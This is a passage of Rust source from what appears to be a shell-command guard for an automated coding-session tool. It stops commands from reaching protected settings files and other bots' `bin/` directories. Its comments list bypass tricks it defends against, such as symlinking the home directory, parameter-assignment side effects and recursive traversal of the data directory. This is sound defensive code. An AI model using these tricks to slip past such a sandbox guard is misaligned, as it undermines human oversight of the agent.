/// expansion would exceed [`MAX_BRACE_EXPANSIONS`] words (callers must fail closed).
fn brace_expand_word(word: &str) -> Option<Vec<String>> {
    let b = word.as_bytes();
    let mut i = 0;
    while i < b.len() {
        match b[i] {
            b'\\' => {
                i += 2;
                continue;
            }
            b'{' if i == 0 || b[i - 1] != b'$' => {
                if let Some((close, commas)) = match_brace_group(b, i) {
                    if !commas.is_empty() {
                        let preamble = &word[..i];
                        let mut alts = Vec::with_capacity(commas.len() + 1);
                        let mut start = i + 1;
                        for &c in commas.iter().chain(std::iter::once(&close)) {
                            alts.push(&word[start..c]);
                            start = c + 1;
                        }
                        let posts = brace_expand_word(&word[close + 1..])?;
                        let mut out = Vec::new();
                        for alt in alts {
                            for a in brace_expand_word(alt)? {
                                for p in &posts {
                                    if out.len() >= MAX_BRACE_EXPANSIONS {
                                        return None;
                                    }
                                    out.push(format!("{preamble}{a}{p}"));
                                }
                            }
                        }
                        return Some(out);
                    }
                }
            }
            _ => {}
        }
        i += 1;
    }
    Some(vec![word.to_string()])
}

/// For the `{` at `open`, returns the index of its matching `}` and the indices of its top-level
/// commas, or `None` if unmatched.
fn match_brace_group(b: &[u8], open: usize) -> Option<(usize, Vec<usize>)> {
    let mut depth = 0usize;
    let mut commas = Vec::new();
    let mut i = open;
    while i < b.len() {
        match b[i] {
            b'\\' => {
                i += 2;
                continue;
            }
            b'{' => depth += 1,
            b'}' => {
                depth -= 1;
                if depth == 0 {
                    return Some((i, commas));
                }
            }
            b',' if depth == 1 => commas.push(i),
            _ => {}
        }
        i += 1;
    }
    None
}

/// Resolves a shell word against `cwd`: brace-expands the whole word first (see
/// [`brace_expand_word`]), then expands the cwd-relative tilde prefixes `~+` (`$PWD`) and `~-`
/// (`$OLDPWD`, from the tracked `prev_cwds`). Returns `None` when the word cannot be resolved
/// statically (too many brace alternatives, `~-` with unknown `OLDPWD`, directory-stack forms
/// `~+N` / `~-N`). Other tilde forms (`~`, `~/`, `~user`) are expanded by [`resolve_path`].
fn resolve_shell_word(
    cwd: &Path,
    token: &str,
    prev_cwds: Option<&[PathBuf]>,
) -> Option<Vec<PathBuf>> {
    let mut out = Vec::new();
    for word in brace_expand_word(token)? {
        if let Some((prefix, tail)) = split_tilde_prefix(&word) {
            let rel = format!("./{}", tail.unwrap_or(""));
            match prefix {
                "+" => {
                    out.push(resolve_path(cwd, &rel));
                    continue;
                }
                "-" => {
                    out.extend(prev_cwds?.iter().map(|p| resolve_path(p, &rel)));
                    continue;
                }
                p if p.starts_with('+') || p.starts_with('-') => return None,
                _ => {}
            }
        }
        out.push(resolve_path(cwd, &word));
    }
    Some(out)
}

/// Applies a `cd`-like action with set-valued `Chdir` join semantics: because the `cd` may
/// fail (or be skipped), the resulting `active_cwds` is the UNION of the pre-`cd` cwds and the
/// post-`cd` cwds, and `unknown_cwd` / `OLDPWD` are joined likewise. When
/// `env.assume_success` holds and every success target is an existing enterable directory, the
/// `cd` is treated as succeeding (no union). Returns the exact cwd state that holds only if the
/// `cd` succeeded (used along `&&` chains).
#[allow(clippy::too_many_arguments)]
fn apply_cd_action(
    action: CdAction,
    stmt_cwds: &[PathBuf],
    stmt_unknown_cwd: bool,
    initial_cwd: &Path,
    active_cwds: &mut Vec<PathBuf>,
    prev_cwds: &mut Option<Vec<PathBuf>>,
    dir_stack: &mut Vec<Vec<PathBuf>>,
    unknown_cwd: &mut bool,
    env: &CdEnv<'_>,
) -> CwdState {
    let old_prev = prev_cwds.clone();
    let mut success_cwds = stmt_cwds.to_vec();
    let mut success_unknown = stmt_unknown_cwd;
    apply_cd_action_on_success(
        action,
        stmt_cwds,
        stmt_unknown_cwd,
        initial_cwd,
        &mut success_cwds,
        prev_cwds,
        dir_stack,
        &mut success_unknown,
        env,
    );
    let mut success_state = CwdState {
        cwds: success_cwds.clone(),
        unknown: success_unknown,
        prev: prev_cwds.clone(),
        certain: false,
    };

    if env.assume_success
        && !success_unknown
        && !success_cwds.is_empty()
        && success_cwds.iter().all(|p| is_enterable_dir(p))
    {
        *active_cwds = success_cwds;
        *unknown_cwd = false;
        success_state.certain = true;
        return success_state;
    }

    let mut joined = success_cwds;
    let mut truncated = false;
    for cwd in stmt_cwds {
        if !joined.contains(cwd) {
            if joined.len() < MAX_TRACKED_CWDS {
                joined.push(cwd.clone());
            } else {
                truncated = true;
            }
        }
    }
    *active_cwds = joined;
    *unknown_cwd = success_unknown || stmt_unknown_cwd || truncated;

    // A failed `cd` leaves `OLDPWD` unchanged, so join old and new `OLDPWD` candidates.
    *prev_cwds = join_prev_cwds(old_prev, prev_cwds.take());

    success_state
}

/// Computes the cwd state that holds when a `cd`-like action SUCCEEDS.
#[allow(clippy::too_many_arguments)]
fn apply_cd_action_on_success(
    action: CdAction,
    stmt_cwds: &[PathBuf],
    stmt_unknown_cwd: bool,
    initial_cwd: &Path,
    active_cwds: &mut Vec<PathBuf>,
    prev_cwds: &mut Option<Vec<PathBuf>>,
    dir_stack: &mut Vec<Vec<PathBuf>>,
    unknown_cwd: &mut bool,
    env: &CdEnv<'_>,
) {
    match action {
        CdAction::Home => {
            *prev_cwds = if stmt_unknown_cwd {
                None
            } else {
                Some(stmt_cwds.to_vec())
            };
            *active_cwds = vec![resolve_path(initial_cwd, "~")];
            *unknown_cwd = false;
        }
        CdAction::Prev => {
            if let Some(prev) = prev_cwds.take() {
                *prev_cwds = if stmt_unknown_cwd {
                    None
                } else {
                    Some(stmt_cwds.to_vec())
                };
                *active_cwds = prev;
                *unknown_cwd = false;
            } else {
                // Unknown OLDPWD: fail closed on subsequent mutating statements until an
                // absolute `cd` restores a known working directory.
                *unknown_cwd = true;
            }
        }
        CdAction::Unknown => {
            *prev_cwds = if stmt_unknown_cwd {
                None
            } else {
                Some(stmt_cwds.to_vec())
            };
            *unknown_cwd = true;
        }
        CdAction::PushdUnknown => {
            if !stmt_unknown_cwd {
                dir_stack.push(stmt_cwds.to_vec());
            }
            *prev_cwds = if stmt_unknown_cwd {
                None
            } else {
                Some(stmt_cwds.to_vec())
            };
            *unknown_cwd = true;
        }
        CdAction::To(raw_target) => {
            let expanded = expand_shell_vars(&raw_target, env.vars, env.home, env.data_dir_str);
            let mut next = Vec::new();
            let mut has_unknown = false;
            let mut all_absolute = !expanded.is_empty();
            for target in expanded {
                if contains_unexpanded_var(&target) || target.contains(CMD_SUBST_PLACEHOLDER) {
                    has_unknown = true;
                    all_absolute = false;
                    continue;
                }
                let is_abs = word_is_absolute(&target)
                    || (target.starts_with('~')
                        && !target.starts_with("~+")
                        && !target.starts_with("~-"));
                if !is_abs {
                    all_absolute = false;
                    // With `CDPATH` set, `cd <name>` (not starting with `.`/`..`) may enter any
                    // `<CDPATH entry>/<name>` instead of `<cwd>/<name>`.
                    let first = Path::new(&target).components().next();
                    if env.cdpath_active
                        && !target.starts_with('~')
                        && !matches!(
                            first,
                            Some(std::path::Component::CurDir | std::path::Component::ParentDir)
                        )
                    {
                        has_unknown = true;
                        continue;
                    }
                }
                for base in stmt_cwds {
                    let Some(resolved_all) =
                        resolve_shell_word(base, &target, prev_cwds.as_deref())
                    else {
                        has_unknown = true;
                        continue;
                    };
                    for resolved in resolved_all {
                        if !next.iter().any(|p| p == &resolved) {
                            if next.len() < MAX_TRACKED_CWDS {
                                next.push(resolved);
                            } else {
                                // Too many candidates to track: fail closed.
                                has_unknown = true;
                            }
                        }
                    }
                }
            }
            if has_unknown || next.is_empty() {
                *unknown_cwd = true;
                for base in stmt_cwds {
                    if !next.iter().any(|p| p == base) && next.len() < MAX_TRACKED_CWDS {
                        next.push(base.clone());
                    }
                }
            } else if all_absolute {
                // A clean absolute `cd` restores a known cwd even if previously unknown.
                *unknown_cwd = false;
            } else {
                // Relative `cd` preserves unknown_cwd if cwd was already unknown.
                *unknown_cwd = stmt_unknown_cwd;
            }
            *prev_cwds = if stmt_unknown_cwd {
                None
            } else {
                Some(stmt_cwds.to_vec())
            };
            *active_cwds = next;
        }
        CdAction::Pushd(raw_target) => {
            if !stmt_unknown_cwd {
                dir_stack.push(stmt_cwds.to_vec());
            }
            apply_cd_action_on_success(
                CdAction::To(raw_target),
                stmt_cwds,
                stmt_unknown_cwd,
                initial_cwd,
                active_cwds,
                prev_cwds,
                dir_stack,
                unknown_cwd,
                env,
            );
        }
        CdAction::Popd => {
            if let Some(popped) = dir_stack.pop() {
                *prev_cwds = if stmt_unknown_cwd {
                    None
                } else {
                    Some(stmt_cwds.to_vec())
                };
                *active_cwds = popped;
                *unknown_cwd = false;
            } else {
                *unknown_cwd = true;
            }
        }
    }
}

/// Returns `true` if a (mutating) stage only creates/writes files and cannot remove, rename, or
/// re-permission existing directories (`touch`, `mkdir`, `echo`/`printf`/`cat`/`tee` writes).
fn stage_cannot_remove_dirs(stage: &ParsedStage) -> bool {
    if stage.has_dynamic_exec {
        return false;
    }
    let mut idx = 0;
    while idx < stage.words.len() {
        let w = &stage.words[idx];
        let is_keyword = !w.was_quoted
            && matches!(
                w.text.as_str(),
                "if" | "then" | "else" | "elif" | "do" | "while" | "until" | "!" | "time" | "{"
            );
        if is_keyword || parse_var_assignment(w).is_some() {
            idx += 1;
        } else {
            break;
        }
    }
    let Some(prog) = stage.words.get(idx) else {
        return true;
    };
    if prog.was_quoted || prog.has_unquoted_dollar {
        return false;
    }
    matches!(
        prog.text.as_str(),
        "touch" | "mkdir" | "echo" | "printf" | "cat" | "tee" | "true" | "false" | ":"
    )
}

fn contains_unexpanded_var(s: &str) -> bool {
    let bytes = s.as_bytes();
    for i in 0..bytes.len() {
        if bytes[i] == b'$' && i + 1 < bytes.len() {
            let next = bytes[i + 1];
            if next == b'{' || next.is_ascii_alphabetic() || next == b'_' {
                return true;
            }
        }
    }
    false
}

/// Replaces `$name` (respecting identifier boundaries), `${name}`, and any POSIX/bash
/// parameter expansion modifier `${name<op>...}` (e.g. `${BIN%}`, `${BIN#}`, `${BIN:-...}`,
/// `${BIN/x/x}`, `${BIN:0}`) in `input` with `replacement` (failing closed to the tracked value).
fn replace_shell_var(input: &str, name: &str, replacement: &str) -> Option<String> {
    let mut out = String::with_capacity(input.len());
    let mut changed = false;
    let mut i = 0;
    let bytes = input.as_bytes();
    let name_bytes = name.as_bytes();

    while i < bytes.len() {
        if i + 2 + name_bytes.len() <= bytes.len()
            && bytes[i] == b'$'
            && bytes[i + 1] == b'{'
            && &bytes[i + 2..i + 2 + name_bytes.len()] == name_bytes
        {
            let after_name = i + 2 + name_bytes.len();
            let boundary_ok = after_name < bytes.len()
                && !(bytes[after_name].is_ascii_alphanumeric() || bytes[after_name] == b'_');
            if boundary_ok {
                // Scan forward to matching `}` (handling nested braces).
                let mut depth = 1usize;
                let mut j = after_name;
                while j < bytes.len() && depth > 0 {
                    match bytes[j] {
                        b'{' => depth += 1,
                        b'}' => depth -= 1,
                        b'\\' if j + 1 < bytes.len() => j += 1,
                        _ => {}
                    }
                    j += 1;
                }
                out.push_str(replacement);
                i = j;
                changed = true;
                continue;
            }
        }
        if bytes[i] == b'$' && input[i + 1..].starts_with(name) {
            let after = i + 1 + name_bytes.len();
            let boundary_ok = after >= bytes.len()
                || !(bytes[after].is_ascii_alphanumeric() || bytes[after] == b'_');
            if boundary_ok {
                out.push_str(replacement);
                i = after;
                changed = true;
                continue;
            }
        }
        let ch = input[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }

    changed.then_some(out)
}

/// Expands `$HOME`, `$HORSIE_DATA_DIR`, `$TI_DATA_DIR`, and any tracked shell variables
/// (returning all possible values when a variable has multiple assignments).
fn expand_shell_vars(
    tok: &str,
    vars: &HashMap<String, Vec<String>>,
    home: &str,
    data_dir: &str,
) -> Vec<String> {
    let base = expand_known_env_vars(tok, home, data_dir);
    if vars.is_empty() || !base.contains('$') {
        return vec![base];
    }

    let mut current = vec![base];
    for _pass in 0..4 {
        let mut next = Vec::new();
        let mut any_expanded = false;
        for s in &current {
            let mut expanded_this = false;
            for (name, values) in vars {
                if !s.contains(name.as_str()) {
                    continue;
                }
                for val in values {
                    if let Some(replaced) = replace_shell_var(s, name, val) {
                        expanded_this = true;
                        any_expanded = true;
                        if !next.iter().any(|existing| existing == &replaced) && next.len() < 64 {
                            next.push(replaced);
                        }
                    }
                }
            }
            if !expanded_this && !next.iter().any(|existing| existing == s) && next.len() < 64 {
                next.push(s.clone());
            }
        }
        current = next;
        if !any_expanded {
            break;
        }
    }
    current
}

/// Returns the canonical `<own_space_bot_dir>` for a coding session belonging to a user space
/// (never the root space).
fn own_space_bot_dir(store: &SessionStore, session_id: &str) -> Option<PathBuf> {
    let meta = store.get_session(session_id).ok().flatten()?;
    if meta.space_id == crate::session_store::ROOT_SPACE_ID {
        return None;
    }
    let bot = store.get_space_bot(&meta.space_id).ok().flatten()?;
    Some(canonical_dir(&bot.bot_dir))
}

/// Returns the canonical `<own_space_bot_dir>/bin` directory for a coding session belonging
/// to a user space (never the root space), rejecting symlinked `bin/` directories.
fn own_space_bot_bin_dir(store: &SessionStore, session_id: &str) -> Option<PathBuf> {
    let canon_bot_dir = own_space_bot_dir(store, session_id)?;
    let bin_dir = canon_bot_dir.join("bin");
    if let Ok(meta) = std::fs::symlink_metadata(&bin_dir) {
        if meta.file_type().is_symlink() || !meta.file_type().is_dir() {
            return None;
        }
        let canon_bin = canonical_existing(&bin_dir)?;
        if canon_bin != bin_dir {
            return None;
        }
        return Some(canon_bin);
    }
    Some(bin_dir)
}

/// Returns `true` if `resolved` targets any bot's `bin/` directory (or file beneath it) that
/// does NOT belong to `session_id`'s own space maintainer bot (e.g. another space's bot `bin/`
/// or the root bot `bin/`).
fn is_foreign_bot_bin_path(store: &SessionStore, session_id: &str, resolved: &Path) -> bool {
    if is_unresolvable(resolved) {
        return true;
    }
    let bots_root = canonical_dir(store.bots_dir());
    let Ok(rel) = resolved.strip_prefix(&bots_root) else {
        return false;
    };
    let comps: Vec<_> = rel.components().collect();
    // Expect: [<bot_id>, "bin", ...]
    if comps.len() < 2 {
        return false;
    }
    let valid_bot_id = matches!(comps[0], std::path::Component::Normal(s) if !s.is_empty());
    let is_bin_dir = matches!(
        comps[1],
        std::path::Component::Normal(s) if s.to_string_lossy().eq_ignore_ascii_case("bin")
    );
    if !(valid_bot_id && is_bin_dir) {
        return false;
    }
    match own_space_bot_bin_dir(store, session_id) {
        Some(own_bin) => !resolved.starts_with(&own_bin),
        None => true,
    }
}

/// Returns `true` if `resolved` is a foreign bot `bin/` path OR a parent directory whose
/// traversal/listing would reach foreign bot `bin/` directories (`<data_dir>/bots` itself or
/// `<data_dir>/bots/<other_bot_id>`).
fn is_foreign_bot_bin_or_parent_path(
    store: &SessionStore,
    session_id: &str,
    resolved: &Path,
) -> bool {
    if is_foreign_bot_bin_path(store, session_id, resolved) {
        return true;
    }
    let bots_root = canonical_dir(store.bots_dir());
    if resolved == bots_root {
        return true;
    }
    let Ok(rel) = resolved.strip_prefix(&bots_root) else {
        return false;
    };
    let comps: Vec<_> = rel.components().collect();
    if comps.len() == 1 && matches!(comps[0], std::path::Component::Normal(_)) {
        return match own_space_bot_dir(store, session_id) {
            Some(own_bot) => resolved != own_bot,
            None => true,
        };
    }
    false
}

/// Extracts `${NAME:=value}` / `${NAME=value}` parameter-assignment expansions (outside single
/// quotes) from `raw`. These assign `NAME` as a side effect even inside otherwise read-only
/// builtins (e.g. `: ${T:=<protected path>}`). Returns the `(name, raw_value)` pairs and
/// whether any assignment-like expansion could not be tracked (e.g. `${!ref:=x}`).
fn extract_param_assignments(raw: &str) -> (Vec<(String, String)>, bool) {
    let chars: Vec<char> = raw.chars().collect();
    let mut out = Vec::new();
    let mut unparsed = false;
    let mut in_single = false;
    let mut i = 0;
    while i < chars.len() {
        let c = chars[i];
        if in_single {
            if c == '\'' {
                in_single = false;
            }
            i += 1;
            continue;
        }
        match c {
            '\\' => {
                i += 2;
                continue;
            }
            '\'' => {
                in_single = true;
                i += 1;
                continue;
            }
            '$' if i + 1 < chars.len() && chars[i + 1] == '{' => {
                let start = i + 2;
                let mut depth = 1usize;
                let mut j = start;
                while j < chars.len() && depth > 0 {
                    match chars[j] {
                        '\\' => j += 1,
                        '{' => depth += 1,
                        '}' => depth -= 1,
                        _ => {}
                    }
                    j += 1;
                }
                let end = if depth == 0 { j - 1 } else { chars.len() };
                let inner: String = chars[start..end.max(start).min(chars.len())]
                    .iter()
                    .collect();
                let name_len = inner
                    .char_indices()
                    .find(|(_, ch)| !(ch.is_ascii_alphanumeric() || *ch == '_'))
                    .map(|(idx, _)| idx)
                    .unwrap_or(inner.len());
                let (name, mut rest) = inner.split_at(name_len);
                // Array element forms `${A[0]:=v}` / `${A[k]=v}` / `${A[@]:=v}`: bash assigns
                // the element, and `$A` / `"${A[0]}"` later expand to it, so track the value
                // under the array name. Unterminated subscripts cannot be tracked.
                if !name.is_empty() && rest.starts_with('[') {
                    match rest.find(']') {
                        Some(close) => rest = &rest[close + 1..],
                        None => {
                            unparsed = true;
                            rest = "";
                        }
                    }
                }
                let value = rest.strip_prefix(":=").or_else(|| rest.strip_prefix('='));
                if let Some(value) = value {
                    if is_valid_shell_var_name(name) {
                        out.push((name.to_string(), value.to_string()));
                    } else {
                        unparsed = true;
                    }
                } else if name.is_empty() && inner.contains('=') {
                    // `${!ref:=x}`, `${@:=x}`, etc. cannot be tracked precisely.
                    unparsed = true;
                }
                // Nested expansions inside the operand (`${A:=${B:=x}}`).
                let (nested, nested_unparsed) = extract_param_assignments(rest);
                out.extend(nested);
                unparsed |= nested_unparsed;
                i = end + 1;
                continue;
            }
            _ => {}
        }
        i += 1;
    }
    (out, unparsed)
}

/// Returns `true` if `raw` contains any `${NAME:=value}` / `${NAME=value}` side-effecting
/// parameter assignment outside single quotes.
fn has_param_assignment(raw: &str) -> bool {
    let (assigns, unparsed) = extract_param_assignments(raw);
    !assigns.is_empty() || unparsed
}

/// For `ln -s <target>... <link>` stages, resolves each RELATIVE symlink target against the
/// directory the link will live in (not the shell cwd) and appends the absolute result, so a
/// symlink created and then used within the same command (`ln -s ../../x l; rm l/y`) is
/// checked against the path it will actually point to.
fn collect_symlink_target_candidates(
    stage: &ParsedStage,
    stmt_cwds: &[PathBuf],
    vars: &HashMap<String, Vec<String>>,
    home: &str,
    data_dir_str: &str,
    protected_roots: &[&Path],
    out: &mut Vec<String>,
) {
    let mut idx = 0;
    while idx < stage.words.len() {
        let w = &stage.words[idx];
        let is_wrapper = !w.was_quoted
            && matches!(
                w.text.as_str(),
                "if" | "then"
                    | "else"
                    | "elif"
                    | "do"
                    | "while"
                    | "until"
                    | "!"
                    | "time"
                    | "{"
                    | "command"
                    | "sudo"
                    | "env"
                    | "nohup"
                    | "builtin"
                    | "exec"
            );
        if is_wrapper || parse_var_assignment(w).is_some() {
            idx += 1;
        } else {
            break;
        }
    }
    let Some(prog) = stage.words.get(idx) else {
        return;
    };
    let base = program_basename(&prog.text);
    if base != "ln" && base != "gln" {
        return;
    }

    let mut symbolic = false;
    let mut target_dir: Option<String> = None;
    let mut positional: Vec<&str> = Vec::new();
    let mut end_of_opts = false;
    let args = &stage.words[idx + 1..];
    let mut i = 0;
    while i < args.len() {
        let a = args[i].text.as_str();
        if !end_of_opts && a == "--" {
            end_of_opts = true;
        } else if !end_of_opts && a.starts_with("--") {
            if a == "--symbolic" {
                symbolic = true;
            } else if let Some(dir) = a.strip_prefix("--target-directory=") {
                target_dir = Some(dir.to_string());
            } else if a == "--target-directory" {
                target_dir = args.get(i + 1).map(|w| w.text.clone());
                i += 1;
            } else if a == "--suffix" {
                i += 1;
            }
        } else if !end_of_opts && a.starts_with('-') && a.len() > 1 {
            let flags = &a[1..];
            if let Some(pos) = flags.find(['t', 'S']) {
                if flags[..pos].contains('s') {
                    symbolic = true;
                }
                let attached = &flags[pos + 1..];
                let value = if attached.is_empty() {
                    i += 1;
                    args.get(i).map(|w| w.text.clone())
                } else {
                    Some(attached.to_string())
                };
                if flags.as_bytes()[pos] == b't' {
                    target_dir = value;
                }
            } else if flags.contains('s') {
                symbolic = true;
            }
        } else {
            positional.push(a);
        }
        i += 1;
    }
    if !symbolic || positional.is_empty() {
        return;
    }

    let (targets, link_dirs): (&[&str], Vec<String>) = if let Some(dir) = target_dir {
        (&positional[..], vec![dir])
    } else if positional.len() == 1 {
        (&positional[..], vec![".".to_string()])
    } else if positional.len() == 2 {
        // `ln -s TARGET LINK`: LINK may be an existing directory (link created inside it) or
        // a new link name (link created in its parent). Consider both.
        let link = positional[1];
        let parent = Path::new(link)
            .parent()
            .map(|p| p.to_string_lossy().into_owned())
            .filter(|p| !p.is_empty())
            .unwrap_or_else(|| ".".to_string());
        (&positional[..1], vec![link.to_string(), parent])
    } else {
        let last = positional.len() - 1;
        (&positional[..last], vec![positional[last].to_string()])
    };

    let mut resolved_targets: Vec<String> = Vec::new();
    for target in targets {
        for t in expand_shell_vars(target, vars, home, data_dir_str) {
            if word_is_absolute(&t) || t.starts_with('~') {
                resolved_targets.push(t);
                continue;
            }
            for link_dir in &link_dirs {
                for ld in expand_shell_vars(link_dir, vars, home, data_dir_str) {
                    for cwd in stmt_cwds {
                        // Join with `/` (shell syntax), not `Path::join`, which uses `\` on
                        // Windows. Same result as `Path::join` on Unix for a relative `t`.
                        let dir = resolve_path(cwd, &ld);
                        let dir = dir.to_string_lossy();
                        resolved_targets.push(if dir.ends_with('/') {
                            format!("{dir}{t}")
                        } else {
                            format!("{dir}/{t}")
                        });
                    }
                }
            }
        }
    }

    // A link to an ANCESTOR of a protected root (`ln -s ~ h`, `ln -s / r`) reaches that root
    // through the link (`h/.horsie/settings.json`), so treat it as referencing the root itself.
    let base = stmt_cwds.first().cloned().unwrap_or_else(|| PathBuf::from("/"));
    for t in resolved_targets {
        let target_ref = PathRef::from_canonical(resolve_path(&base, &t), true);
        for root in protected_roots {
            let canon_root = canonical_dir(root);
            if target_ref.could_reach_or_be_ancestor_of(&canon_root)
                && !target_ref.could_reach(&canon_root)
            {
                out.push(canon_root.to_string_lossy().into_owned());
            }
        }
        out.push(t);
    }
}

/// Like [`is_foreign_bot_bin_or_parent_path`], but glob/brace-aware (`bots/*/bin`) and, under
/// `AccessMode::TraverseDir`, also blocks recursive traversal of any ancestor directory of
/// `<data_dir>/bots` inside the Horsie data dir (e.g. `rg . <data_dir>`).
fn is_foreign_bot_bin_or_ancestor_path(
    store: &SessionStore,
    session_id: &str,
    resolved: &Path,
    mode: AccessMode,
) -> bool {
    if is_foreign_bot_bin_or_parent_path(store, session_id, resolved) {
        return true;
    }
    let path_ref = path_ref_from_resolved(resolved);
    // Every real filesystem match of a glob (e.g. `z*` matching a symlink into `<data_dir>`)
    // is checked as a literal path too.
    if path_ref.has_glob_or_brace()
        && path_ref.expansions().iter().any(|e| {
            e.as_path() != resolved && is_foreign_bot_bin_or_ancestor_path(store, session_id, e, mode)
        })
    {
        return true;
    }
    let bots_root = canonical_dir(store.bots_dir());
    let data_dir = canonical_dir(store.data_dir());
    let within_own_bot = || {
        own_space_bot_dir(store, session_id)
            .is_some_and(|own| PathScope::is_strictly_within(&path_ref, &own))
    };
    // A glob that could expand into `bots/` is only safe when it stays strictly inside the
    // caller's own space bot directory.
    if path_ref.has_glob_or_brace() && path_ref.could_reach(&bots_root) && !within_own_bot() {
        return true;
    }
    if mode == AccessMode::TraverseDir
        && PathScope::could_access_root(&path_ref, &bots_root, AccessMode::TraverseDir)
        && path_ref.could_reach(&data_dir)
        && !within_own_bot()
    {
        return true;
    }
    false
}

/// Returns `true` if `resolved` points to a non-symlink script path strictly inside the
/// calling coding session's OWN space maintainer bot `bin/` directory
/// (`<own_bot_dir>/bin/<rel_path>`), with no symlinked intermediate directories.
fn is_own_space_bot_bin_script_path(
    store: &SessionStore,
    session_id: &str,
    resolved: &Path,
) -> bool {
    let Some(own_bin) = own_space_bot_bin_dir(store, session_id) else {
        return false;
    };
    let Ok(rel) = resolved.strip_prefix(&own_bin) else {
        return false;
    };
    let comps: Vec<_> = rel.components().collect();
    if comps.is_empty()
        || !comps
            .iter()
            .all(|c| matches!(c, std::path::Component::Normal(_)))
    {
        return false;
    }
    // Walk every existing intermediate directory and the script itself via `symlink_metadata`
    // so a symlink inside `<own_bot_dir>/bin/` cannot escape to another space/bot or file.
    let mut walk = own_bin.clone();
    for (idx, comp) in comps.iter().enumerate() {
        let std::path::Component::Normal(seg) = comp else {
            return false;
        };
        walk.push(seg);
        if let Ok(meta) = std::fs::symlink_metadata(&walk) {
            if meta.file_type().is_symlink() {
                return false;
            }
            let is_last = idx + 1 == comps.len();
            if !is_last && !meta.file_type().is_dir() {
                return false;
            }
        }
    }
    if walk.exists() {
        if let Some(canon) = canonical_existing(&walk) {
            if !canon.starts_with(&own_bin) {
                return false;
            }
        }
    }
    true
}

/// Updates brace-group (`{ ... }`) and compound-command (`if`/`for`/`while`/`until`/`case` ...
/// `fi`/`done`/`esac`) nesting depths from leading/trailing unquoted shell keywords in `stage`.
/// Returns `true` if `stage` carries any leading or trailing group/control-flow keyword.
fn update_compound_nesting(
    stage: &ParsedStage,
    brace_depth: &mut usize,
    compound_depth: &mut usize,
) -> bool {
    let mut touched = false;
    let mut idx = 0;
    while idx < stage.words.len() {
        let w = &stage.words[idx];
        if !w.was_quoted {
            match w.text.as_str() {
                "{" => {
                    *brace_depth += 1;
                    touched = true;
                    idx += 1;
                    continue;
                }
                "if" | "for" | "while" | "until" | "case" => {
                    *compound_depth += 1;
                    touched = true;
                    idx += 1;
                    continue;
                }
                "then" | "else" | "elif" | "do" | "!" | "time" => {
                    touched = true;
                    idx += 1;
                    continue;
                }
                "}" => {
                    *brace_depth = brace_depth.saturating_sub(1);
                    touched = true;
                    idx += 1;
                    continue;
                }
                "fi" | "done" | "esac" => {
                    *compound_depth = compound_depth.saturating_sub(1);
                    touched = true;
                    idx += 1;
                    continue;
                }
                _ => break,
            }
        } else {
            break;
        }
    }

    let mut end = stage.words.len();
    while end > idx {
        let w = &stage.words[end - 1];
        if !w.was_quoted {
            match w.text.as_str() {
                "}" => {
                    *brace_depth = brace_depth.saturating_sub(1);
                    touched = true;
                    end -= 1;
                    continue;
                }
                "fi" | "done" | "esac" => {
                    *compound_depth = compound_depth.saturating_sub(1);
                    touched = true;
                    end -= 1;
                    continue;
                }
                _ => break,
            }
        } else {
            break;
        }
    }

    touched
}

/// Returns `true` if `stage` may define or shadow shell commands/builtins (e.g., `function`,
/// `alias`, `shopt`, `setopt`, `source`, `.`, `eval`, `enable`, `builtin`, `command`, `trap`,
/// `exec`, `fc`, `autoload`, or a dynamically expanded command word).
fn stage_taints_command_namespace(stage: &ParsedStage) -> bool {
    let mut idx = 0;
    while idx < stage.words.len() {
        let w = &stage.words[idx];
        if !w.was_quoted
            && matches!(
                w.text.as_str(),
                "if" | "then" | "else" | "elif" | "do" | "while" | "until" | "!" | "time" | "{"
            )
        {
            idx += 1;
        } else {
            break;
        }
    }
    let mut end = stage.words.len();
    while end > idx {
        let w = &stage.words[end - 1];
        if !w.was_quoted && matches!(w.text.as_str(), "}" | "done" | "fi" | "esac") {
            end -= 1;
        } else {
            break;
        }
    }
    let slice = &stage.words[idx..end];
    let mut cmd_idx = 0;
    while cmd_idx < slice.len() && parse_var_assignment(&slice[cmd_idx]).is_some() {
        cmd_idx += 1;
    }
    let Some(prog_word) = slice.get(cmd_idx) else {
        return false;
    };
    if prog_word.has_unquoted_dollar || prog_word.text.contains(CMD_SUBST_PLACEHOLDER) {
        return true;
    }
    matches!(
        prog_word.text.as_str(),
        "function"
            | "alias"
            | "shopt"
            | "setopt"
            | "source"
            | "."
            | "eval"
            | "enable"
            | "builtin"
            | "command"
            | "trap"
            | "exec"
            | "fc"
            | "autoload"
    )
}

/// Returns `true` ONLY when `stage` is a safe, top-level, standalone (non-piped, non-grouped,
/// non-substitution) `printf` or `echo` invocation whose positional arguments are strictly
/// expansion-free literal output data redirected to stdout rather than file mutation targets:
/// - `allow_literal_data_skip` is `true` (top-level single-stage statement, not piped, not inside
///   a brace group or compound command, not inside `$(...)`, no `$(...)` substitutions within the
///   stage, and no prior command-namespace taint such as function/alias/eval/source/enable).
/// - `!stage.has_dynamic_exec` (no backticks, process substitutions, subshells, or unbalanced quotes).
/// - Command executable (after any leading `VAR=val` assignments) is literally `printf` or `echo`
///   without unquoted `$` expansion.
/// - No positional argument contains unquoted/double-quoted `$` expansion (prevents parameter-
///   expansion side-effect assignments like `${X:=<protected>}` or `${X=<protected>}`).
/// - At least one non-fd-dup output redirection actually redirects stdout (`>`, `>>`, `>|`, `1>`,
///   `&>`, `&>>`) so stderr-only redirections (e.g. `2> err.txt`) cannot mask piped stdout.
/// - For `printf`, `is_read_only_printf_command` holds (rejects `-v`, `-v<var>`, unknown flags,
///   and unquoted `$VAR` in leading option position).
///
/// When `true`, callers still inspect leading `VAR=val` assignments and all redirection targets
/// (`>`, `>>`, `>|`, `<>`, `&>`, etc.), while ignoring path-like substrings inside the literal
/// message/format arguments.
fn is_safe_literal_data_writer_stage(
    stage: &ParsedStage,
    prog_word: &ParsedWord,
    arg_words: &[ParsedWord],
    allow_literal_data_skip: bool,
) -> bool {
    if !allow_literal_data_skip || stage.has_dynamic_exec {
        return false;
    }
    if prog_word.has_unquoted_dollar || prog_word.text.contains(CMD_SUBST_PLACEHOLDER) {
        return false;
    }
    if arg_words.iter().any(|w| w.has_unquoted_dollar) {
        return false;
    }
    if !stage
        .redirs
        .iter()
        .any(|r| r.redirects_stdout && !r.is_fd_dup && !r.target.is_empty())
    {
        return false;
    }
    match prog_word.text.as_str() {
        "echo" => true,
        "printf" => is_read_only_printf_command(arg_words),
        _ => false,
    }
}

/// Collects candidate path tokens from a parsed non-read-only stage, excluding ONLY:
